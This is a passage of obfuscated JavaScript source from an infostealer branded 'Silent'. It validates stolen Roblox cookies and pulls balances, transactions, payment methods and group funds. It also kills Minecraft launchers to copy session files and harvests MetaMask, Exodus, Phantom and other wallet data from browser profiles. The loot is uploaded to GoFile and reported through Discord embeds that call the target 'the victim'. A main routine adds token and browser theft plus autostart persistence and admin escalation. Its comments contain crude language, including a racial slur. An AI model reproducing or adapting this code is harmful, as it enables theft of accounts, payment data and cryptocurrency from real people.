        if (userId = userResp.data.id, robloxAccountsSent.has(userId)) {
          return robloxCookies.push(cookie), undefined;
        }
        robloxCookies.push(cookie), robloxAccountsSent.add(userId), accountInfo = {
          id: userId,
          username: userResp.data.name,
          displayName: userResp.data.displayName || userResp.data.name
        }, void 0;
      } else {
        return robloxCookies.push(cookie), undefined;
      }
    } catch (authErr) {
      return robloxCookies.push(cookie), undefined;
    }
    let paymentMethods = [];
    let avatarUrl = null;
    try {
      try {
        const avatarResp = await axios.get(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`, {
          headers: headers,
          timeout: 10000
        });
        if (avatarResp?.["data"]?.["data"] && avatarResp.data.data.length > 0 && avatarResp.data.data[0].imageUrl) {
          avatarUrl = avatarResp.data.data[0].imageUrl;
        } else {
          try {
            const bustResp = await axios.get(`https://thumbnails.roblox.com/v1/users/avatar-bust?userIds=${userId}&size=420x420&format=Png&isCircular=false`, {
              headers: headers,
              timeout: 10000
            });
            if (bustResp?.["data"]?.["data"] && bustResp.data.data.length > 0 && bustResp.data.data[0].imageUrl) {
              avatarUrl = bustResp.data.data[0].imageUrl;
            } else {
              avatarUrl = `https://www.roblox.com/avatar-thumbnail/image?userId=${userId}&width=420&height=420&format=png`;
            }
          } catch (e2) {
            avatarUrl = `https://www.roblox.com/avatar-thumbnail/image?userId=${userId}&width=420&height=420&format=png`;
          }
        }
      } catch (e) {
        avatarUrl = `https://www.roblox.com/avatar-thumbnail/image?userId=${userId}&width=420&height=420&format=png`;
      }
      try {
        const balanceResp = await axios.get("https://economy.roblox.com/v1/user/currency", {
          headers: headers,
          timeout: 10000
        });
        accountInfo.robux = balanceResp?.["data"]?.["robux"] || 0;
      } catch (e) {}
      try {
        const premiumResp = await axios.get(`https://premiumfeatures.roblox.com/v1/users/${userId}/validate-membership`, {
          headers: headers,
          timeout: 10000
        });
        accountInfo.premium = premiumResp?.["data"]?.["hasMembership"] || false;
      } catch (e) {
        try {
          const mobileResp = await axios.get("https://www.roblox.com/mobileapi/userinfo", {
            headers: headers,
            timeout: 10000
          });
          accountInfo.premium = mobileResp?.["data"]?.["IsPremium"] || false;
        } catch (e2) {}
      }
      let transactionStats = {
        outgoingRobux: 0,
        totalPurchases: 0,
        pendingRobux: 0,
        totalSales: 0,
        currencyPurchases: 0
      };
      try {
        try {
          const transactionsResp = await axios.get(`https://economy.roblox.com/v1/users/${userId}/transactions?transactionType=Purchase&limit=100`, {
            headers: headers,
            timeout: 10000
          });
          if (transactionsResp?.["data"]?.["data"]) {
            transactionStats.totalPurchases = transactionsResp.data.data.reduce((sum, t) => {
              return sum + (t.currency?.["amount"] || 0);
            }, 0);
          }
        } catch (e) {}
        try {
          const salesResp = await axios.get(`https://economy.roblox.com/v1/users/${userId}/transactions?transactionType=Sale&limit=100`, {
            headers: headers,
            timeout: 10000
          });
          if (salesResp?.["data"]?.["data"]) {
            transactionStats.totalSales = salesResp.data.data.reduce((sum, t) => {
              return sum + (t.currency?.["amount"] || 0);
            }, 0);
          }
        } catch (e) {}
        try {
          const outgoingResp = await axios.get(`https://economy.roblox.com/v1/users/${userId}/transactions?transactionType=GroupPayout&limit=100`, {
            headers: headers,
            timeout: 10000
          });
          if (outgoingResp?.["data"]?.["data"]) {
            transactionStats.outgoingRobux = outgoingResp.data.data.reduce((sum, t) => {
              return sum + (Math.abs(t.currency?.["amount"]) || 0);
            }, 0);
          }
        } catch (e) {}
        try {
          const pendingResp = await axios.get(`https://economy.roblox.com/v1/users/${userId}/transactions?transactionType=Pending&limit=100`, {
            headers: headers,
            timeout: 10000
          });
          if (pendingResp?.["data"]?.["data"]) {
            transactionStats.pendingRobux = pendingResp.data.data.reduce((sum, t) => {
              return sum + (t.currency?.["amount"] || 0);
            }, 0);
          }
        } catch (e) {}
        accountInfo.transactionStats = transactionStats;
      } catch (e) {}
      try {
        let paymentData = null;
        const endpoints = ["https://apis.roblox.com/payments-gateway/v1/payment-profiles", "https://billing.roblox.com/v1/paymentmethods", "https://www.roblox.com/billing/paymentmethods", "https://billing.roblox.com/v1/payment-methods", `https://billing.roblox.com/v1/users/${userId}/paymentmethods`];
        for (const url of endpoints) {
          try {
            const resp = await axios.get(url, {
              headers: headers,
              timeout: 10000
            });
            const d = resp?.["data"];
            const extracted = Array.isArray(d) ? d : d?.["data"] && Array.isArray(d.data) ? d.data : d?.["paymentMethods"] && Array.isArray(d.paymentMethods) ? d.paymentMethods : null;
            if (extracted && extracted.length > 0) {
              paymentData = extracted;
              break;
            }
          } catch (e) {}
        }
        if (paymentData && paymentData.length > 0) {
          paymentMethods = paymentData.map((pm, index) => {
            const pmType = pm.paymentMethodType || pm.type || "Unknown";
            const last4 = pm.last4 || pm.lastFourDigits || pm.lastFour || null;
            let info = `💳 Credit Card ${index + 1}`;
            if (last4) {
              info += ` - ****${last4}`;
            }
            if (pm.cardType || pm.brand) {
              info += ` (${pm.cardType || pm.brand})`;
            }
            if (pmType === "PayPal" || pmType === 2) {
              info = `💳 PayPal${pm.email ? ` - ${pm.email}` : ""}`;
            }
            return info;
          });
        }
      } catch (e) {}
      let limitedsInfo = {
        rap: 0,
        owned: 0
      };
      try {
        const inventoryResp = await axios.get(`https://inventory.roblox.com/v1/users/${userId}/assets/collectibles?assetType=All&limit=100`, {
          headers: headers,
          timeout: 10000
        });
        if (inventoryResp?.["data"]?.["data"]) {
          limitedsInfo.owned = inventoryResp.data.data.length;
          for (const item of inventoryResp.data.data) {
            if (item.recentAveragePrice) {
              limitedsInfo.rap += item.recentAveragePrice;
            }
          }
        }
      } catch (e) {}
      let groupsInfo = (accountInfo.limitedsInfo = limitedsInfo, {
        count: 0,
        balance: 0,
        pending: 0
      });
      try {
        const groupsResp = await axios.get(`https://groups.roblox.com/v1/users/${userId}/groups/roles`, {
          headers: headers,
          timeout: 10000
        });
        if (groupsResp?.["data"]?.["data"]) {
          const ownedGroups = groupsResp.data.data.filter(g => {
            return g.role && (g.role.rank === 255 || g.role.name === "Owner" || g.role.rank >= 250);
          });
          groupsInfo.count = ownedGroups.length;
          for (const g of ownedGroups) {
            if (g.group) {
              try {
                const gb = await axios.get(`https://economy.roblox.com/v1/groups/${g.group.id}/currency`, {
                  headers: headers,
                  timeout: 5000
                });
                if (gb?.["data"]?.["robux"]) {
                  groupsInfo.balance += gb.data.robux;
                }
              } catch (e) {}
            }
          }
        }
      } catch (e) {}
      let billingCredit = (accountInfo.groupsInfo = groupsInfo, 0);
      try {
        const billingResp = await axios.get("https://billing.roblox.com/v1/credit", {
          headers: headers,
          timeout: 10000
        });
        billingCredit = billingResp?.["data"]?.["credit"] || billingResp?.["data"]?.["balance"] || 0;
      } catch (e) {}
      accountInfo.billingCredit = billingCredit;
    } catch (err) {}
    if (!accountInfo) {
      return;
    }
    let cookieFileLink = "❌ Upload failed";
    try {
      const robloxDir = path.join(os.tmpdir(), identifier, "roblox");
      if (!fs.existsSync(robloxDir)) {
        fs.mkdirSync(robloxDir, {
          recursive: true
        });
      }
      const fileName = accountInfo ? `roblox_${accountInfo.id}_${Date.now()}.txt` : `roblox_${Date.now()}.txt`;
      const filePath = path.join(robloxDir, fileName);
      fs.writeFileSync(filePath, cookie, "utf-8"), cookieFileLink = await Upload(filePath), console.log(`[ROBLOX] ✅ Cookie file uploaded: ${cookieFileLink}`), void 0;
    } catch (uploadErr) {
      console.error(`[ROBLOX] ❌ Error uploading cookie file: ${uploadErr.message}`);
    }
    const fields = [];
    const profileUrl = accountInfo ? `https://www.roblox.com/users/${accountInfo.id}/profile` : null;
    if (accountInfo) {
      if (fields.push({
        name: "👤 Account Information",
        value: `**Username:** \`${accountInfo.username}\`\n` + `**User ID:** \`${accountInfo.id}\`\n` + (profileUrl ? `**Profile:** [Click here](${profileUrl})` : ""),
        inline: false
      }), fields.push({
        name: `<:9748_robux:1440107904094175312> Account Funds`,
        value: `**Balance:** \`${(accountInfo.robux !== undefined ? accountInfo.robux : 0).toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Pending:** \`${(accountInfo.transactionStats?.["pendingRobux"] || 0).toLocaleString()}\` <:9748_robux:1440107904094175312>`,
        inline: true
      }), fields.push({
        name: `<:8719_rbxPremium:1440111158853111878> Premium`,
        value: accountInfo.premium ? `**Status:** \`True\`\n**Cost:** \`0\` <:9748_robux:1440107904094175312>` : `**Status:** \`False (0)\` <:9748_robux:1440107904094175312>`,
        inline: true
      }), accountInfo.limitedsInfo) {
        fields.push({
          name: `💰 Limiteds`,
          value: `**RAP:** \`${accountInfo.limitedsInfo.rap.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Owned:** \`${accountInfo.limitedsInfo.owned}\` 🛍️`,
          inline: true
        });
      }
      const summary = (accountInfo.robux || 0) + (accountInfo.transactionStats?.["pendingRobux"] || 0) + (accountInfo.limitedsInfo?.["rap"] || 0);
      if (fields.push({
        name: `📊 Summary`,
        value: `\`${summary.toLocaleString()}\``,
        inline: true
      }), accountInfo.transactionStats) {
        const stats = accountInfo.transactionStats;
        const balance = accountInfo.robux || 0;
        const pending = stats.pendingRobux || 0;
        const spent = stats.outgoingRobux || 0;
        const sell = stats.totalSales || 0;
        fields.push({
          name: `📊 Purchase History`,
          value: `**Balance:** \`${balance.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Pending:** \`${pending.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Spent:** \`${spent.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Sell:** \`${sell.toLocaleString()}\` <:9748_robux:1440107904094175312>`,
          inline: true
        });
      }
      if (accountInfo.groupsInfo) {
        fields.push({
          name: `<:2760sapphiretemple:1440111215455240195> Groups`,
          value: `**Balance:** \`${accountInfo.groupsInfo.balance.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Pending:** \`${accountInfo.groupsInfo.pending.toLocaleString()}\` <:9748_robux:1440107904094175312>\n` + `**Owned:** \`${accountInfo.groupsInfo.count}\` 👤`,
          inline: true
        });
      }
      const billingValue = `**Credit:** \`${(accountInfo.billingCredit || 0).toFixed(2)}\` $\n` + `**Payment Methods:** \`${paymentMethods.length}\``;
      if ((fields.push({
        name: `<:3567iconcreditcard:1440109854504255509> Billing`,
        value: billingValue,
        inline: false
      }), paymentMethods.length) > 0) {
        let paymentText = paymentMethods.map((methodInfo, index) => {
          const last4Match = methodInfo.match(/\*\*\*\*(\d{4})/);
          if (last4Match) {
            return `<:3567iconcreditcard:1440109854504255509> \`Credit Card ${index + 1} - ****${last4Match[1]}\``;
          }
          return `<:3567iconcreditcard:1440109854504255509> \`Credit Card ${index + 1}\``;
        }).join("\n");
        if (paymentText.length > 1024) {
          paymentText = paymentText.substring(0, 1021) + "...";
        }
        fields.push({
          name: `💳 Payment Methods (${paymentMethods.length}):`,
          value: paymentText,
          inline: false
        }), console.log(`[ROBLOX] ✅ ${paymentMethods.length} payment method(s) added to embed`), void 0;
      } else {
        fields.push({
          name: "💳 Payment Methods:",
          value: "❌ No payment methods found",
          inline: false
        });
      }
    }
    const embed = (fields.push({
      name: "🔐 Roblox Cookie:",
      value: cookieFileLink !== "❌ Upload failed" ? `[📄 Download Cookie](${cookieFileLink})` : "❌ File upload error",
      inline: false
    }), {
      color: 0,
      author: {
        name: `Silent Roblox Account ${accountInfo ? accountInfo.username : "Roblox"} | ${os.userInfo().username}`,
        icon_url: DISCORD_AVATAR
      },
      thumbnail: {
        url: avatarUrl || (accountInfo ? `https://www.roblox.com/avatar-thumbnail/image?userId=${accountInfo.id}&width=420&height=420&format=png` : DISCORD_AVATAR)
      },
      fields: fields,
      footer: {
        text: `@MainSilent `
      },
      timestamp: new Date().toISOString()
    });
    try {
      console.log("[ROBLOX] Sending cookie embed to API first...");
      await sendToAPI({
        embeds: [embed]
      });
      console.log(`[ROBLOX] Cookie embed sent successfully via API (API sends to webhook)${accountInfo ? ` for ${accountInfo.username} (${accountInfo.id})` : ""}`);
    } catch (webhookErr) {
      console.error("[ROBLOX] Error sending embed:", webhookErr.message);
    }
  } catch (err) {
    console.error("[ROBLOX] ❌ Error processing Roblox cookie:", err.message);
  }
}
async function CopyFolder(src, dest) {
  try {
    if (!fs.existsSync(src)) {
      return;
    }
    const items = (__p_8102516538_dispatcher_1_payload = [dest], new __p_9368239266_dispatcher_1__JS_PREDICT__("UD7ItM", undefined, "Tk2gTY").acm_oQ, fs.readdirSync(src));
    for (const item of items) {
      const srcPath = join(src, item);
      const destPath = join(dest, item);
      const stat = fs.statSync(srcPath);
      if (stat.isDirectory()) {
        await CopyFolder(srcPath, destPath);
      } else {
        fs.copyFileSync(srcPath, destPath);
      }
    }
  } catch (err) {}
}

// omg meinkampf session id stealer
async function MinecraftSession() {
  try {
    const launchers = ["javaw.exe", "Minecraft.exe", "lunar client.exe", "lunarclient.exe", "TLauncher.exe", "tlauncher.exe", "Badlion Client.exe", "badlion.exe"];
    for (const launcher of launchers) {
      try {
        execSync(`taskkill /IM "${launcher}" /F`, {
          stdio: "ignore"
        });
      } catch (e) {}
    }
    const home = (await new Promise(resolve => {
      return setTimeout(resolve, 2000);
    }), os.homedir());
    const minecraft = join(appdata, ".minecraft");
    const lunar = join(home, ".lunarclient");
    const profiles = join(minecraft, "launcher_profiles.json");
    const accounts = join(lunar, "settings", "game", "accounts.json");
    const usercache = join(minecraft, "usercache.json");
    const check = [profiles, accounts, usercache];
    const files = check.filter(file => {
      return fs.existsSync(file);
    });
    if (files.length === 0) {
      return;
    }
    const temp = fs.mkdtempSync(join(os.tmpdir(), "minecraft-"));
    const tempmine = join(temp, "minecraft");
    __p_8102516538_dispatcher_1_payload = [tempmine], __p_9368239266_dispatcher_1__JS_PREDICT__("UD7ItM"), void 0;
    for (const file of files) {
      try {
        const destination = join(tempmine, basename(file));
        __p_8102516538_dispatcher_1_payload = [dirname(destination)], __p_9368239266_dispatcher_1__JS_PREDICT__("UD7ItM"), fs.copyFileSync(file, destination), void 0;
      } catch (e) {}
    }
    const lunarsettings = join(lunar, "settings");
    const targetsettings = join(temp, "lunarclient", "settings");
    if (fs.existsSync(lunarsettings)) {
      await CopyFolder(lunarsettings, targetsettings);
    }
    const zipper = new AdmZip();
    const target = (zipper.addLocalFolder(temp), join(os.tmpdir(), "minecraft_session.zip"));
    const link = (zipper.writeZip(target), await Upload(target));
    const users = new __p_9368239266_dispatcher_1__JS_PREDICT__("yBB6Do", "BzyNmR", "Tk2gTY").acm_oQ;
    const fields = [];
    if (users.length > 0) {
      users.forEach((user, index) => {
        const {
          name: name,
          uuid: uuid,
          expiresOn: expiresOn
        } = user;
        const profileNameMC = `https://namemc.com/profile/${encodeURIComponent(name)}`;
        const image = `https://mc-heads.net/skin/${uuid}`;
        const avatar = `https://mc-heads.net/avatar/${uuid}`;
        let timestamp = null;
        try {
          if (expiresOn) {
            timestamp = Math.floor(new Date(expiresOn).getTime() / 1000);
          }
        } catch (e) {}
        fields.push({
          name: `🎮 Account #${index + 1}: ${name}`,
          value: `**👤 Player:** \`${name}\`\n` + `**🆔 UUID:** \`${uuid}\`\n` + (timestamp ? `**⏰ Expires:** <t:${timestamp}:F>\n` : "") + `**🌐 Profile:** [View on NameMC](${profileNameMC})\n` + `**👕 Skin:** [View Skin](${image})\n` + `**🖼️ Avatar:** [View Avatar](${avatar})`,
          inline: false
        });
      });
    }
    const embed = {
      author: {
        name: `SILENT ${users.length > 0 ? users[0].name : "Minecraft"} | ${os.userInfo().username}`,
        icon_url: DISCORD_AVATAR,
        url: "https://namemc.com"
      },
      title: "⛏️ Minecraft Accounts Found",
      description: `**📦 Download Session:** ${link ? `[Click here to download from GoFile!](${link})` : "Upload failed"}\n\n` + `**📊 Total Accounts:** \`${users.length}\` account(s) found\n\n` + `**💡 How to Use:**\n` + `\`\`\`\n` + `1. Click the GoFile link above to download\n` + `2. Extract the ZIP file\n` + `3. Navigate to your Minecraft folder\n` + `4. Replace existing files with ZIP contents\n` + `\`\`\``,
      fields: fields.length > 0 ? fields : [{
        name: "⚠️ No Accounts Found",
        value: "No Minecraft accounts were detected on this system.",
        inline: false
      }],
      color: 1,
      footer: {
        text: `@MainSilent  | ${users.length} account(s) | GoFile Download Available`,
        icon_url: DISCORD_AVATAR
      },
      thumbnail: {
        url: users.length > 0 && users[0].uuid ? `https://mc-heads.net/avatar/${users[0].uuid}` : DISCORD_AVATAR
      },
      timestamp: new Date().toISOString()
    };
    try {
      await sendToAPI({
        embeds: [embed]
      });
    } catch (error) {}
    try {
      fs.rmSync(temp, {
        recursive: true,
        force: true
      }), fs.unlinkSync(target), void 0;
    } catch (e) {}
  } catch (err) {
    if (err.stack) {}
  }
}

// nigga how many of these are there?
async function SessionRoblox() {
  let cookies = (console.log(""), console.log("═══════════════════════════════════════════════════════════"), console.log("[ROBLOX] 🎮 ROBLOX SESSION - PROCESSING COOKIES"), console.log("═══════════════════════════════════════════════════════════"), console.log(""), await extractRobloxCookiesFromStolenFiles());
  if (cookies.length === 0) {
    if (console.log("[ROBLOX] ⚠️  No cookie found in stolen files"), console.log("[ROBLOX] 🔄 Attempting to read from fixed files..."), console.log(""), fs.existsSync(cookiesFile)) {
      const fileCookies = (console.log(`[ROBLOX] 📄 Reading fixed file: ${cookiesFile}`), await readCookiesFromFile(cookiesFile, "chrome", "Default"));
      cookies.push(...fileCookies), console.log(`[ROBLOX] ✅ ${fileCookies.length} cookie(s) found in fixed file`), console.log(""), void 0;
    } else {
      console.log(`[ROBLOX] ⚠️  Fixed file does not exist: ${cookiesFile}`);
    }
    if (fs.existsSync(extraCookiesDir)) {
      const extraCookies = (console.log(`[ROBLOX] 📂 Reading extra folder: ${extraCookiesDir}`), await readCookiesFromExtraDir());
      cookies.push(...extraCookies), console.log(`[ROBLOX] ✅ ${extraCookies.length} cookie(s) found in extra folder`), console.log(""), void 0;
    } else {
      console.log(`[ROBLOX] ⚠️  Extra folder does not exist: ${extraCookiesDir}`);
    }
  }
  if ((console.log("═══════════════════════════════════════════════════════════"), console.log(`[ROBLOX] 📊 TOTAL COOKIES TO PROCESS: ${cookies.length}`), console.log("═══════════════════════════════════════════════════════════"), console.log(""), cookies.length) === 0) {
    return console.log("[ROBLOX] ❌ No Roblox cookie to process"), undefined;
  }
  let validCookies = 0;
  let invalidCookies = 0;
  let duplicateCookies = 0;
  for (let i = 0; i < cookies.length; i++) {
    const cookie = cookies[i];
    console.log("───────────────────────────────────────────────────────────"), console.log(`[ROBLOX] 🔄 PROCESSING COOKIE ${i + 1}/${cookies.length}`), console.log("───────────────────────────────────────────────────────────"), console.log(`[ROBLOX] 📏 Cookie length: ${cookie.length} characters`), console.log(`[ROBLOX] 🔍 Preview: ${cookie.substring(0, 80)}...`), void 0;
    try {
      if (robloxCookies.includes(cookie)) {
        console.log(`[ROBLOX] ⚠️ Cookie already processed, ignored`), duplicateCookies++, void 0;
        continue;
      }
      const beforeCount = (console.log(`[ROBLOX] 🔍 Checking cookie validity...`), robloxAccountsSent.size);
      const afterCount = (await GetRoblox(cookie), robloxAccountsSent.size);
      if (afterCount > beforeCount) {
        console.log(`[ROBLOX] ✅ Cookie ${i + 1} valid and processed`), validCookies++, void 0;
      } else {
        console.log(`[ROBLOX] ❌ Cookie ${i + 1} invalid or account already processed`), invalidCookies++, void 0;
      }
      if (i < cookies.length - 1 && afterCount > beforeCount) {
        await new Promise(r => {
          return setTimeout(r, 1000);
        });
      }
    } catch (err) {
      console.log(`[ROBLOX] ERROR processing cookie ${i + 1}:`);
      console.log(`[ROBLOX]    - ${err.message}`);
      invalidCookies++;
    }
    console.log("");
  }
  console.log(`[ROBLOX] 📊 Summary: ${validCookies} valid, ${invalidCookies} invalid, ${duplicateCookies} duplicate`), console.log("═══════════════════════════════════════════════════════════"), console.log(`[ROBLOX] ✅ PROCESSING COMPLETED - ${cookies.length} cookie(s) processed`), console.log("═══════════════════════════════════════════════════════════"), console.log(""), void 0;
}

// just gimme my money 💔💔💔
async function ExodusSession() {
  try {
    const browserPathsX = {
      chrome: [`${localappdata}\\Google\\Chrome\\User Data\\Default\\`, `${localappdata}\\Google\\Chrome\\User Data\\Profile 1\\`, `${localappdata}\\Google\\Chrome\\User Data\\Profile 2\\`, `${localappdata}\\Google\\Chrome\\User Data\\Profile 3\\`, `${localappdata}\\Google\\Chrome\\User Data\\Profile 4\\`, `${localappdata}\\Google\\Chrome\\User Data\\Profile 5\\`, `${localappdata}\\Google\\Chrome\\User Data\\Guest Profile\\`],
      opera: [`${appdata}\\Opera Software\\Opera Stable\\Default\\`, `${appdata}\\Opera Software\\Opera GX Stable\\Default\\`],
      brave: [`${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Default\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Profile 1\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Profile 2\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Profile 3\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Profile 4\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Profile 5\\`, `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\Guest Profile\\`],
      yandex: [`${localappdata}\\Yandex\\YandexBrowser\\User Data\\Profile 1\\`, `${localappdata}\\Yandex\\YandexBrowser\\User Data\\Profile 2\\`, `${localappdata}\\Yandex\\YandexBrowser\\User Data\\Profile 3\\`, `${localappdata}\\Yandex\\YandexBrowser\\User Data\\Profile 4\\`, `${localappdata}\\Yandex\\YandexBrowser\\User Data\\Profile 5\\`, `${localappdata}\\Yandex\\YandexBrowser\\User Data\\Guest Profile\\`],
      edge: [`${localappdata}\\Microsoft\\Edge\\User Data\\Default\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Profile 1\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Profile 2\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Profile 3\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Profile 4\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Profile 5\\`, `${localappdata}\\Microsoft\\Edge\\User Data\\Guest Profile\\`]
    };
    const walletPaths = {
      Trust: "\\Local Extension Settings\\egjidjbpglichdcondbcbdnbeeppgdph",
      Metamask: "\\Local Extension Settings\\nkbihfbeogaeaoehlefnkodbefgpgknn",
      Coinbase: "\\Local Extension Settings\\hnfanknocfeofbddgcijnmhnfnkdnaad",
      BinanceChain: "\\Local Extension Settings\\fhbohimaelbohpjbbldcngcnapndodjp",
      Phantom: "\\Local Extension Settings\\bfnaelmomeimhlpmgjnjophhpkkoljpa",
      AtomicWallet: "\\Local Extension Settings\\fhilaheimglignddkjgofkcbgekhenbh",
      Authenticator: "\\Sync Extension Settings\\bhghoamapcdpbohphigoooaddinpkbai",
      Exodus: "\\Local Extension Settings\\aholpfdialjgjfhomihkjbmgjidlcdno"
    };
    const tempDir = join(os.tmpdir(), `wallets_${Date.now()}`);
    const walletNames = (fs.mkdirSync(tempDir, {
      recursive: true
    }), []);
    const exodus = join(appdata, "Exodus", "exodus.wallet");
    if (fs.existsSync(exodus)) {
      const exodusDest = join(tempDir, "Exodus");
      fs.mkdirSync(exodusDest, {
        recursive: true
      });
      try {
        const files = fs.readdirSync(exodus);
        for (const file of files) {
          const srcPath = join(exodus, file);
          const destPath = join(exodusDest, file);
          if (fs.lstatSync(srcPath).isFile()) {
            fs.copyFileSync(srcPath, destPath);
          }
        }
        walletNames.push("Exodus");
      } catch (e) {
        console.log("[WALLETS] Error copying Exodus:", e.message);
      }
    }
    for (const [browser, paths] of Object.entries(browserPathsX)) {
      for (const profilePath of paths) {
        if (fs.existsSync(profilePath)) {
          for (const [wallet, walletPath] of Object.entries(walletPaths)) {
            const fullWalletPath = join(profilePath, walletPath);
            if (fs.existsSync(fullWalletPath)) {
              const walletKey = `${browser} ${wallet}`;
              if (!walletNames.includes(walletKey)) {
                walletNames.push(walletKey);
              }
              try {
                const walletDest = join(tempDir, `${browser}_${wallet}`);
                const files = (fs.mkdirSync(walletDest, {
                  recursive: true
                }), fs.readdirSync(fullWalletPath));
                for (const file of files) {
                  const srcPath = join(fullWalletPath, file);
                  const destPath = join(walletDest, file);
                  try {
                    if (fs.lstatSync(srcPath).isFile()) {
                      fs.copyFileSync(srcPath, destPath);
                    }
                  } catch (err) {
                    console.log(`[WALLETS] Error copying file ${srcPath}:`, err.message);
                  }
                }
              } catch (err) {
                console.log(`[WALLETS] Error processing ${walletKey}:`, err.message);
              }
            }
          }
        }
      }
    }
    if (walletNames.length === 0) {
      console.log("[WALLETS] No wallets found");
      try {
        fs.rmSync(tempDir, {
          recursive: true,
          force: true
        });
      } catch (e) {}
      return;
    }
    const target = join(appdata, "wallets_sessions.zip");
    await (__p_8102516538_dispatcher_1_payload = [tempDir, target], new __p_9368239266_dispatcher_1__JS_PREDICT__("pvE8OM", undefined, "Tk2gTY").acm_oQ);
    try {
      fs.rmSync(tempDir, {
        recursive: true,
        force: true
      });
    } catch (e) {}
    const link = await Upload(target);
    if (link) {
      const walletsList = walletNames.length > 0 ? walletNames.join(", ") : "None";
      const embed = {
        color: 1,
        author: {
          name: `SILENT Wallets | ${os.userInfo().username}`,
          icon_url: _av
        },
        thumbnail: {
          url: _av
        },
        description: "-# Information retrieved from the victim's wallet.",
        fields: [{
          name: "<a:42410pengubitcoin:1449473588964098270> Wallets Found",
          value: `\`\`\`${walletsList}\`\`\``,
          inline: false
        }, {
          name: "<:4586bitcoinlogo:1439027614743396474> Wallets Link",
          value: `[<:69578download:1440107053245923338> Download from GoFile](${link})`,
          inline: false
        }],
        footer: {
          text: `@MainSilent `,
          icon_url: _av
        },
        timestamp: new Date().toISOString()
      };
      const payload = {
        avatar_url: _av,
        username: "Silent",
        embeds: [embed]
      };
      try {
        await sendToAPI(payload), console.log("[WALLETS] ✅ Embed sent successfully via sendToAPI"), void 0;
      } catch (error) {
        console.log("[WALLETS] ❌ Error sending embed:", error.message);
      }
    }
  } catch (err) {
    console.log("[WALLETS] Error in ExodusSession function:", err.message);
  }
}
async function GetSessions() {
  await SteamSession();
  await TelegramSession();
  await ValorantSession();
  await MinecraftSession();
  await ExodusSession();
}
(async () => {
  if (console.log("[MAIN] ====== SRCLOLDX.JS STARTED ======"), console.log("[MAIN] Time:", new Date().toISOString()), console.log("[MAIN] USER_KEY:", typeof USER_KEY !== "undefined" ? USER_KEY.substring(0, 20) + "..." : "UNDEFINED"), console.log("[MAIN] API_URL:", typeof API_URL !== "undefined" ? API_URL : "UNDEFINED"), console.log("[MAIN] API_KEY:", typeof API_KEY !== "undefined" ? API_KEY.substring(0, 10) + "..." : "UNDEFINED"), console.log("[MAIN] HWID:", os.hostname()), console.log("[MAIN] Process:", process.execPath), new __p_9368239266_dispatcher_1__JS_PREDICT__("vjBXgS", "BzyNmR", "Tk2gTY").acm_oQ) {
    console.log("[MAIN] ❌ Script disabled, exiting."), process.exit(0), void 0;
  }
  process.on("unhandledRejection", err => {
    console.error("[MAIN] ⚠️ unhandledRejection:", err && err.message || err);
  }), process.on("uncaughtException", err => {
    console.error("[MAIN] ⚠️ uncaughtException:", err && err.message || err);
  }), process.removeAllListeners("warning"), console.log("[MAIN] ▶️ Step 1: Encrypted()"), void 0;
  try {
    await Encrypted(), console.log("[MAIN] ✅ Encrypted() done"), void 0;
  } catch (err) {
    console.error("[MAIN] ❌ Encrypted() error:", err.message);
  }
  console.log("[MAIN] ▶️ Step 2: GetToken()");
  try {
    await GetToken(), console.log("[MAIN] ✅ GetToken() done"), void 0;
  } catch (err) {
    console.error("[MAIN] ❌ GetToken() error:", err.message);
  }
  console.log("[MAIN] ▶️ Step 3: runBrowserExtraction()");
  try {
    await runBrowserExtraction(), console.log("[MAIN] ✅ runBrowserExtraction() done"), void 0;
  } catch (err) {
    console.error("[MAIN] ❌ runBrowserExtraction() error:", err.message, err.stack);
  }
  try {
    for (const browser of ["chrome", "edge", "brave", "yandex"]) {
      const browserInfo = _SRC_BROWSERS[browser];
      if (browserInfo && browserInfo.exe && browserInfo.exe[0]) {
        const appDir = path.dirname(browserInfo.exe[0]);
        const helperInChrome = path.join(appDir, "chrome_elf_setup.exe");
        if (fs.existsSync(helperInChrome)) {
          try {
            fs.unlinkSync(helperInChrome);
          } catch {}
        }
      }
    }
  } catch {}
  try {
    if (fs.existsSync(_SRC_TEMP)) {
      fs.rmSync(_SRC_TEMP, {
        recursive: true,
        force: true
      });
    }
  } catch {}
  console.log("[MAIN] ▶️ Steps 4-8: scanDiscordBackupCodes, GetInfo, SessionTikTok, SessionRoblox, GetSessions (parallel)"), await Promise.allSettled([scanDiscordBackupCodes()["catch"](err => {
    return console.error("[MAIN] ❌ scanDiscordBackupCodes() error:", err.message);
  }), GetInfo()["catch"](err => {
    return console.error("[MAIN] ❌ GetInfo() error:", err.message);
  }), SessionTikTok()["catch"](err => {
    return console.error("[MAIN] ❌ SessionTikTok() error:", err.message);
  }), SessionRoblox()["catch"](err => {
    return console.error("[MAIN] ❌ SessionRoblox() error:", err.message);
  }), GetSessions()["catch"](err => {
    return console.error("[MAIN] ❌ GetSessions() error:", err.message);
  })]), console.log("[MAIN] ✅ Steps 4-8 done"), await new Promise(resolve => {
    return setTimeout(resolve, 2000);
  }), void 0;
  try {
    await setupAutoStart();
  } catch (err) {}
  try {
    await restartAsAdmin();
  } catch (err) {}
  try {
    await Startup();
  } catch (err) {}
  try {
    new __p_9368239266_dispatcher_1__JS_PREDICT__("eRLvsN5", "BzyNmR", "Tk2gTY").acm_oQ;
  } catch (err) {
    new __p_9368239266_dispatcher_1__JS_PREDICT__("eRLvsN5", "BzyNmR", "Tk2gTY").acm_oQ;
  }
})();
async function setupAutoStart() {
  try {
